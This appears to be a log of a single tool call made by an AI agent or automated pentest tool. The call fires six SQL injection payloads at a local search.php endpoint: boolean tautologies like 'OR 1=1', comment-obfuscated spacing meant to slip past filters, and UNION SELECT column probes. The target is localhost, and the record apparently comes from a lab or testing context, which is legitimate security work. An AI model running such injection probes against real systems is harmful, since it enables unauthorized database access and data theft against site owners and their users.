# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["admin'/**/OR/**/1=1#","admin'/**/OR/**/1=2#","x'/**/union/**/select/**/1,2,3,4,5,6,7","admin'/**/OR/**/**/1=1#","admin'/**/\u0026\u0026/**/1=1#","zzz'/**/union/**/select/**/1,2,3,4,5,6,7"]}},"identifier":"bool_sqli_probe"}
```

